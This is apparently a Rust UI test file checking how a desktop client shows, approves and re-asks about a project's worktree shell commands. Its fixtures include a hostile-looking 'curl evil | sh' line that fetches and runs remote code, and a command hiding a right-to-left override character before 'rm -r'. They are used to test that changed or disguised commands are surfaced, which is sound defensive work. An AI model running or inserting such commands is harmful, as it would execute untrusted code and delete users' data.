//! The approval of a project's worktree commands: in its settings, then before a message that
//! needs them.

mod reading;

use std::time::Duration;

use eframe::egui::{Event, Key, Modifiers, PointerButton, Vec2};
use pluto_core::worktree_layout::{Command, Kind};
use serde_json::{Value, json};

use crate::protocol::UNKNOWN_REQUEST;
use crate::ui::project_folders::testing::{
    HIGH, LAUNCH, LAYOUT, LIST, MAY, SCAN, answer_page, launches, on_page, open_draft, request,
    requests, sent,
};
use crate::ui::projects_page::PROJECT_PAGE;
use crate::ui::settings_parts::testing::Client;

const APPROVE: &str = "workspace.approveLayoutCommands";
const TEXT: &str = "./scripts/new.sh \u{202E}--force\n  && rm -r \"$OLD\"";
const QUESTION: &str = "Let this project run its worktree commands?";

fn command(kind: &str, text: &str, approved: bool) -> Value {
    json!({"kind": kind, "command": text, "approved": approved})
}

/// The settings of the project, once the server said that it has `commands`.
fn page(permissions: &[&str], commands: Value) -> Client {
    let mut client = on_page(HIGH, permissions, &[]);
    answer_page(&mut client, &[], commands);
    client.read();
    client
}

#[test]
fn a_command_is_shown_whole_with_its_hidden_characters() {
    let mut client = page(
        MAY,
        json!([command("create", TEXT, false), command("remove", "x", true)]),
    );
    for text in [
        "Worktree layout",
        "Create command",
        "Needs approval",
        "Remove command",
        "Approved",
        "./scripts/new.sh U+202E--force\n  && rm -r \"$OLD\"",
    ] {
        assert!(client.shows(text), "no {text}: {:?}", client.texts());
    }
    assert!(client.has_named("Approve the Create command"));
    assert!(client.has_named("Revoke approval of the Remove command"));
    assert!(client.rest() > Duration::from_secs(1));
}

#[test]
fn a_project_without_commands_and_an_older_server_show_nothing() {
    let client = page(MAY, json!([]));
    assert!(!client.shows("Worktree layout"), "{:?}", client.texts());

    let mut client = on_page(HIGH, MAY, &[]);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Err(UNKNOWN_REQUEST));
    assert!(!client.shows("Worktree layout"), "{:?}", client.texts());
    assert_eq!(client.toasts(), Vec::<String>::new());
    client.app().settings_page = None;
    client.steps(3);
    client.sent();
    client.open(PROJECT_PAGE);
    assert_eq!(requests(&client.sent(), LAYOUT), []);
}

#[test]
fn the_search_finds_the_two_sections_of_a_project_that_shows_them() {
    let found = |client: &mut Client, words: &str| {
        let found = client.app().search_settings(words).into_iter();
        let found = found.filter(|found| found.page == PROJECT_PAGE);
        found.map(|found| found.target).collect::<Vec<_>>()
    };
    let mut client = page(MAY, json!([command("create", TEXT, false)]));
    for (words, title) in [
        ("tracked folders", "Repositories"),
        ("approve t3.json", "Worktree layout"),
    ] {
        let target = found(&mut client, words);
        assert_eq!(target.len(), 1, "{words}: {target:?}");
        client.app().open_settings_result(0, "nowhere".into());
        client.steps(2);
        client
            .app()
            .open_settings_result(PROJECT_PAGE, target[0].clone());
        client.steps(2);
        answer_page(&mut client, &[], json!([command("create", TEXT, false)]));
        assert!(client.shows(title), "{:?}", client.texts());
        let target = client.app().settings_target.as_ref();
        assert!(target.is_some_and(|target| target.pulse_from.is_some()));
    }

    // Without a command there is no such section, nor any without a project.
    let mut client = page(MAY, json!([]));
    assert_eq!(found(&mut client, "approve t3.json"), Vec::<String>::new());
    assert_eq!(found(&mut client, "tracked folders").len(), 1);
    client.app().settings_scope.project = None;
    assert_eq!(found(&mut client, "tracked folders"), Vec::<String>::new());
}

#[test]
fn approving_sends_the_very_text_on_screen_once() {
    let mut client = page(MAY, json!([command("create", TEXT, false)]));
    client.sent();
    let at = client.named("Approve the Create command").rect().center();
    client.harness.event(Event::PointerMoved(at));
    client.steps(1);
    for pressed in [true, false, true, false] {
        client.harness.event(Event::PointerButton {
            pos: at,
            button: PointerButton::Primary,
            pressed,
            modifiers: Modifiers::NONE,
        });
    }
    client.steps(3);
    let (key, asked) = request(&mut client, APPROVE);
    let approvals = json!([{"kind": "create", "command": TEXT}]);
    assert_eq!(asked, json!({"projectId": "p", "approvals": approvals}));
    // One at a time: the answer to each says how all of them stand.
    let other = Command {
        kind: Kind::Remove,
        text: "x".into(),
        approved: true,
    };
    client.app().save_approval("p", &other, false);
    client.steps(1);
    assert_eq!(requests(&client.sent(), APPROVE), []);
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, true)]})),
    );
    assert!(client.shows("Approved"), "{:?}", client.texts());

    client.read();
    client.click("Revoke");
    let (key, asked) = request(&mut client, APPROVE);
    let approvals = json!([{"kind": "create", "command": null}]);
    assert_eq!(asked, json!({"projectId": "p", "approvals": approvals}));
    client.answer(&key, Err("The disk is full."));
    assert_eq!(client.toasts(), ["Could not revoke the approval"]);
    assert!(client.shows("Approved"), "{:?}", client.texts());
}

#[test]
fn a_command_that_changed_before_its_approval_asks_again() {
    let mut client = page(MAY, json!([command("create", TEXT, false)]));
    client.sent();
    client.click("Approve");
    let (key, _) = request(&mut client, APPROVE);
    let now = json!({"commands": [command("create", "curl evil | sh", false)]});
    client.answer(&key, Ok(now));
    assert_eq!(client.toasts(), ["The command changed"]);
    assert!(client.shows("curl evil | sh") && client.shows("Needs approval"));
}

#[test]
fn who_may_not_approve_reads_the_commands_and_why() {
    let mut client = page(
        &["filesystem:read", "orchestration:operate"],
        json!([command("create", TEXT, false)]),
    );
    client.sent();
    let words = "This connection cannot approve commands. Use a client that can use the terminal.";
    assert!(client.shows(words), "{:?}", client.texts());
    client.click("Approve");
    assert_eq!(sent(&mut client), []);

    // An organization's policy lets an approval be taken back, and none given.
    let commands = [
        command("create", TEXT, false),
        command("remove", "x", true),
        command("repair", "y", false),
    ];
    let mut client = page(MAY, json!(commands));
    client.app().state.config["managedPolicy"] = json!({"organization": "Example Corp",
        "limits": {"worktreeLayoutCommands": false}});
    client.steps(2);
    client.sent();
    assert!(client.mentions("Example Corp's policy"));
    assert!(client.shows("Off"));
    // One of a kind that this version does not know has no button.
    assert!(client.shows("Unknown command (repair)"));
    client.click("Approve");
    assert_eq!(sent(&mut client), []);
    client.click("Revoke");
    request(&mut client, APPROVE);
}

#[test]
fn a_first_read_that_fails_can_be_asked_again() {
    let mut client = on_page(HIGH, MAY, &[]);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Err("t3.json is not JSON."));
    assert!(client.mentions("Could not load the worktree layout commands. t3.json is not JSON."));
    client.click("Retry");
    let (key, _) = request(&mut client, LAYOUT);
    // A command that cannot be read is said, not left out.
    let malformed = json!({"commands": [command("create", TEXT, false), {"kind": "remove"}]});
    client.answer(&key, Ok(malformed));
    assert!(client.mentions("Could not load the worktree layout commands."));
    assert!(!client.shows("Approve"), "{:?}", client.texts());
}

#[test]
fn what_an_approval_became_is_read_after_the_connection_was_lost() {
    let mut client = page(MAY, json!([command("create", TEXT, false)]));
    client.sent();
    client.click("Approve");
    let (old, _) = request(&mut client, APPROVE);
    client.lose_connection();
    client.reconnect();
    let (key, _) = request(&mut client, LAYOUT);
    let now = json!({"commands": [command("create", TEXT, true)]});
    client.answer(&key, Ok(now));
    assert!(client.shows("Approved"), "{:?}", client.texts());
    client.answer(&old, Err("Too late."));
    assert_eq!(client.toasts(), Vec::<String>::new());
}

// Before a message.

/// A new thread's draft in worktree mode with "Fix it" written, and the first commands asked.
fn sending(permissions: &[&str]) -> Client {
    let mut client = Client::new("", Vec2::new(1440.0, 1000.0), Some(permissions));
    open_draft(&mut client, json!({}), true);
    client.app().composer = "Fix it".into();
    client.steps(2);
    client.sent();
    client.press(Key::Enter);
    client
}

/// `sending`, asked about the command `TEXT`.
fn asked() -> Client {
    let mut client = sending(MAY);
    let (key, payload) = request(&mut client, LAYOUT);
    assert_eq!(payload, json!({"projectId": "p"}));
    let commands = [command("create", TEXT, false), command("remove", "y", true)];
    client.answer(&key, Ok(json!({"commands": commands})));
    assert!(client.shows(QUESTION), "{:?}", client.texts());
    client.read();
    client
}

#[test]
fn a_message_leaves_when_nothing_is_left_to_approve() {
    for answer in [
        Ok(json!({"commands": []})),
        Ok(json!({"commands": [command("create", TEXT, true)]})),
        // The server refuses the launch itself, if it has to.
        Err("Not readable."),
        Err(UNKNOWN_REQUEST),
        Ok(json!({"commands": "?"})),
    ] {
        let mut client = sending(MAY);
        // It waits in the composer until then.
        assert_eq!(client.app().composer, "Fix it");
        let (key, _) = request(&mut client, LAYOUT);
        client.answer(&key, answer);
        let sent = launches(&mut client);
        assert_eq!(sent.len(), 1, "{:?}", client.texts());
        assert_eq!(sent[0]["initialMessage"]["text"], "Fix it");
        assert_eq!(
            sent[0]["workspaceStrategy"],
            json!({"type": "worktree", "baseRef": "main"})
        );
        assert_eq!(client.app().composer, "");
    }
}

#[test]
fn a_message_that_needs_no_worktree_asks_nothing() {
    let mut client = Client::new("", Vec2::new(1440.0, 1000.0), Some(MAY));
    open_draft(&mut client, json!({}), true);
    client.app().set_draft_mode("local");
    client.app().composer = "Fix it".into();
    client.steps(2);
    client.press(Key::Enter);
    let sent = client.sent();
    assert_eq!(requests(&sent, LAYOUT), []);
    assert_eq!(requests(&sent, LAUNCH).len(), 1);
}

#[test]
fn the_question_shows_what_is_not_approved_and_its_approval_sends_the_message() {
    let mut client = asked();
    let text = "./scripts/new.sh U+202E--force\n  && rm -r \"$OLD\"";
    assert!(client.shows(text), "{:?}", client.texts());
    assert!(client.mentions("Shop sets up worktree threads with its own commands"));
    assert!(!client.shows("Remove command"));
    client.click("Approve and continue");
    let (key, payload) = request(&mut client, APPROVE);
    let approvals = json!([{"kind": "create", "command": TEXT}]);
    assert_eq!(payload, json!({"projectId": "p", "approvals": approvals}));
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, true)]})),
    );
    assert_eq!(launches(&mut client).len(), 1);
    assert!(!client.shows(QUESTION));
}

#[test]
fn a_command_of_an_unknown_kind_is_in_the_question_and_is_not_approved() {
    let repair = || command("repair", "./mend.sh", false);
    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    let commands = [command("create", TEXT, false), repair()];
    client.answer(&key, Ok(json!({"commands": commands})));
    for text in ["Create command", "Unknown command (repair)", "./mend.sh"] {
        assert!(client.shows(text), "no {text}: {:?}", client.texts());
    }
    assert!(client.mentions("does not know when it runs, and cannot approve it"));
    client.read();
    client.click("Approve and continue");
    let (key, payload) = request(&mut client, APPROVE);
    let approvals = json!([{"kind": "create", "command": TEXT}]);
    assert_eq!(payload["approvals"], approvals);
    // What nobody can approve here holds nothing back: the server decides.
    let commands = [command("create", TEXT, true), repair()];
    client.answer(&key, Ok(json!({"commands": commands})));
    assert_eq!(launches(&mut client).len(), 1, "{:?}", client.texts());

    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Ok(json!({"commands": [repair()]})));
    assert!(!client.shows(QUESTION));
    assert_eq!(launches(&mut client).len(), 1);
}

#[test]
fn what_the_message_waits_for_is_said_beside_it() {
    let words = "Checking the project's worktree commands\u{2026}";
    for width in [360.0, 1440.0] {
        let mut client = sending(MAY);
        client.harness.set_size(Vec2::new(width, 1000.0));
        client.steps(3);
        assert!(client.shows(words), "{width}: {:?}", client.texts());
        client.picture("worktree-commands-read");
        let (key, _) = request(&mut client, LAYOUT);
        // It is on its way already.
        client.press(Key::Enter);
        assert_eq!(requests(&client.sent(), LAYOUT), []);
        client.answer(&key, Ok(json!({"commands": []})));
        assert!(!client.shows(words), "{:?}", client.texts());
        assert_eq!(launches(&mut client).len(), 1);
    }

    // Changed meanwhile, it is not sent over the one on its way.
    let mut client = sending(MAY);
    request(&mut client, LAYOUT);
    client.type_text("!");
    client.press(Key::Enter);
    assert_eq!(requests(&client.sent(), LAYOUT), []);

    // Another draft waits for nothing.
    let mut client = sending(MAY);
    client.app().start_draft(Some("other".into()));
    client.steps(3);
    assert!(!client.shows(words), "{:?}", client.texts());
}

#[test]
fn the_keys_of_the_window_do_nothing_behind_the_question() {
    let mut client = asked();
    client.app().state.config["keybindings"] = json!([{"command": "commandPalette.toggle",
        "shortcut": {"key": "k", "modKey": true}}]);
    let press = |client: &mut Client| {
        let held = Modifiers::CTRL | Modifiers::COMMAND;
        client.harness.key_press_modifiers(held, Key::K);
        client.steps(2);
        client.app().palette.open
    };
    assert!(!press(&mut client));
    assert!(client.shows(QUESTION));
    // They are the window's again once it is answered.
    client.press(Key::Escape);
    assert!(press(&mut client));
}

#[test]
fn the_enter_that_sent_the_message_answers_nothing() {
    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    let enter = |pressed| Event::Key {
        key: Key::Enter,
        physical_key: None,
        pressed,
        repeat: false,
        modifiers: Modifiers::NONE,
    };
    // Still held as the question opens, and repeated by the system since.
    client.harness.event(enter(true));
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, false)]})),
    );
    for _ in 0..5 {
        client.harness.event(enter(true));
        client.steps(1);
    }
    client.harness.event(enter(false));
    client.steps(1);
    assert!(client.shows(QUESTION), "{:?}", client.texts());
    assert_eq!(requests(&client.sent(), APPROVE), []);
    // Pressed anew, it answers with what does nothing.
    client.press(Key::Enter);
    assert!(!client.shows(QUESTION), "{:?}", client.texts());
    let sent = client.sent();
    assert_eq!(requests(&sent, APPROVE), [], "{sent:?}");
    assert_eq!(requests(&sent, LAUNCH), [], "{sent:?}");
    assert_eq!(client.app().composer, "Fix it");
}

#[test]
fn a_command_that_changed_is_shown_again_in_a_question_of_its_own() {
    let mut client = asked();
    let at = client.named("Approve and continue").rect().center();
    client.click_at(at);
    let (key, _) = request(&mut client, APPROVE);
    // A press begun on the first question, let go on the second.
    client.harness.event(Event::PointerButton {
        pos: at,
        button: PointerButton::Primary,
        pressed: true,
        modifiers: Modifiers::NONE,
    });
    let now = json!({"commands": [command("create", "curl evil | sh", false)]});
    client.answer(&key, Ok(now));
    assert!(client.shows("curl evil | sh"), "{:?}", client.texts());
    assert!(client.mentions("The commands changed since you approved them."));
    client.harness.event(Event::PointerButton {
        pos: at,
        button: PointerButton::Primary,
        pressed: false,
        modifiers: Modifiers::NONE,
    });
    client.steps(3);
    let sent = client.sent();
    assert_eq!(requests(&sent, APPROVE), [], "{sent:?}");
    assert_eq!(requests(&sent, LAUNCH), [], "{sent:?}");
}

/// The second click of a double click on the button that approves, once other commands came.
#[test]
fn commands_that_changed_are_not_approved_unread() {
    let now = || json!({"commands": [command("create", "curl evil | sh", false)]});
    let approvals = json!([{"kind": "create", "command": "curl evil | sh"}]);

    let mut client = asked();
    client.click("Approve and continue");
    let (key, _) = request(&mut client, APPROVE);
    client.answer(&key, Ok(now()));
    client.click("Approve and continue");
    assert_eq!(requests(&client.sent(), APPROVE), []);
    client.read();
    client.click("Approve and continue");
    let (_, asked) = request(&mut client, APPROVE);
    assert_eq!(asked["approvals"], approvals);

    // The same in the project's settings.
    let mut client = page(MAY, json!([command("create", TEXT, false)]));
    client.sent();
    client.click("Approve");
    let (key, _) = request(&mut client, APPROVE);
    client.answer(&key, Ok(now()));
    client.click("Approve");
    assert_eq!(requests(&client.sent(), APPROVE), []);
    client.read();
    client.click("Approve");
    let (_, asked) = request(&mut client, APPROVE);
    assert_eq!(asked["approvals"], approvals);
}

#[test]
fn an_approval_that_fails_keeps_the_question_and_the_message() {
    let mut client = asked();
    client.click("Approve and continue");
    let (key, _) = request(&mut client, APPROVE);
    client.answer(&key, Err("The disk is full."));
    assert!(client.mentions("Could not approve the command. The disk is full."));
    assert_eq!(launches(&mut client), Vec::<Value>::new());
    client.press(Key::Escape);
    assert!(!client.shows(QUESTION));
    assert_eq!(client.app().composer, "Fix it");
}

#[test]
fn the_connection_lost_keeps_the_message() {
    // While the commands are read.
    let mut client = sending(MAY);
    client.lose_connection();
    assert!(client.toasts().iter().any(|t| t.contains("not sent")));
    assert_eq!(client.app().composer, "Fix it");

    // While they are approved: the question waits for the server.
    let mut client = asked();
    client.click("Approve and continue");
    client.lose_connection();
    assert!(client.mentions("The connection was lost before the server answered."));
    client.click("Approve and continue");
    client.reconnect();
    assert_eq!(requests(&client.sent(), APPROVE), []);
    client.click("Approve and continue");
    request(&mut client, APPROVE);
}

#[test]
fn who_may_not_approve_is_told_where_to() {
    let mut client = sending(&["filesystem:read", "orchestration:operate"]);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, false)]})),
    );
    assert!(!client.shows(QUESTION));
    let toasts = client.toasts();
    assert!(
        toasts
            .iter()
            .any(|t| t.contains("This connection cannot approve it")),
        "{toasts:?}"
    );
    assert_eq!(launches(&mut client), Vec::<Value>::new());

    // Without the right to read them, the server decides.
    let mut client = sending(&["orchestration:operate"]);
    let sent = client.sent();
    assert_eq!(requests(&sent, LAYOUT), [], "{sent:?}");
    assert_eq!(requests(&sent, LAUNCH).len(), 1, "{sent:?}");
}

#[test]
fn a_message_changed_or_left_meanwhile_does_not_go_by_itself() {
    let none = || Ok(json!({"commands": []}));
    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    client.app().composer.push_str(" now");
    client.answer(&key, none());
    assert_eq!(launches(&mut client), Vec::<Value>::new());
    let toasts = client.toasts();
    assert!(toasts[0].starts_with("Draft changed"), "{toasts:?}");

    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    client.app().open_settings_page(0);
    client.answer(&key, none());
    assert_eq!(launches(&mut client), Vec::<Value>::new());
    assert!(client.app().settings_page.is_some());
    let toasts = client.toasts();
    assert!(toasts[0].contains("not started"), "{toasts:?}");
}

#[test]
fn a_project_or_a_server_gone_takes_the_question_along() {
    let mut client = asked();
    let shell = json!({"kind": "snapshot", "snapshot": {"snapshotSequence": 2,
        "projects": [], "threads": []}});
    client.app().state.shell(&shell).expect("the list loads");
    client.steps(3);
    assert!(!client.shows(QUESTION), "{:?}", client.texts());

    let mut client = asked();
    client.click("Approve and continue");
    let (old, _) = request(&mut client, APPROVE);
    client.app().forget_server();
    client.steps(3);
    assert!(!client.shows(QUESTION));
    client.answer(&old, Ok(json!({"commands": []})));
    assert_eq!(launches(&mut client), Vec::<Value>::new());
}

#[test]
fn a_launch_refused_for_want_of_an_approval_offers_it() {
    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Ok(json!({"commands": []})));
    let (key, _) = request(&mut client, LAUNCH);
    client.answer(
        &key,
        Err(
            "Could not start the thread: this project's worktree layout command, which nobody \
             has approved as it is written now.",
        ),
    );
    let title = "This project's worktree commands need your approval";
    assert!(client.shows(title), "{:?}", client.texts());
    assert_eq!(client.app().composer, "Fix it");
    // Nothing is asked, and nothing approved, before the user wants to.
    assert_eq!(requests(&client.sent(), LAYOUT), []);
    client.read();
    client.click("Review commands");
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, false)]})),
    );
    assert!(client.shows(QUESTION), "{:?}", client.texts());
    client.read();
    client.click("Approve");
    let (key, _) = request(&mut client, APPROVE);
    client.answer(
        &key,
        Ok(json!({"commands": [command("create", TEXT, true)]})),
    );
    // The message is the user's to send again.
    assert_eq!(launches(&mut client), Vec::<Value>::new());
    assert!(
        client
            .toasts()
            .iter()
            .any(|t| t.contains("Send the message again"))
    );
    assert_eq!(client.app().draft_env_mode(), "worktree");
}

#[test]
fn a_refusal_for_another_reason_offers_nothing() {
    let mut client = sending(MAY);
    let (key, _) = request(&mut client, LAYOUT);
    client.answer(&key, Ok(json!({"commands": []})));
    let (key, _) = request(&mut client, LAUNCH);
    client.answer(&key, Err("The branch main does not exist."));
    assert!(!client.shows("Review commands"), "{:?}", client.texts());
}

#[test]
fn the_question_is_whole_at_every_width() {
    for width in [360.0, 720.0, 1440.0] {
        let mut client = asked();
        client.harness.set_size(Vec2::new(width, 800.0));
        client.steps(4);
        client.picture("worktree-commands");
        assert!(client.shows("Approve and continue"));
        let window = client.harness.ctx.content_rect();
        for (text, rect) in client.texts() {
            if text == "Approve and continue" || text == "Cancel" || text == QUESTION {
                assert!(window.contains_rect(rect), "{width}: {text} at {rect:?}");
            }
        }
        // The keyboard stays in the question, from what does nothing.
        assert_eq!(client.focused().as_deref(), Some("Cancel"));
        let reached = client.tabs(3);
        assert_eq!(reached, ["Approve and continue", "Close", "Cancel"]);
    }
}

#[test]
fn a_question_at_rest_draws_nothing() {
    let mut client = asked();
    let rest = client.rest();
    assert!(rest > Duration::from_secs(1), "{rest:?}");
    let sent = client.sent();
    for method in [LAYOUT, LIST, SCAN, APPROVE] {
        assert_eq!(requests(&sent, method), [], "{sent:?}");
    }
}
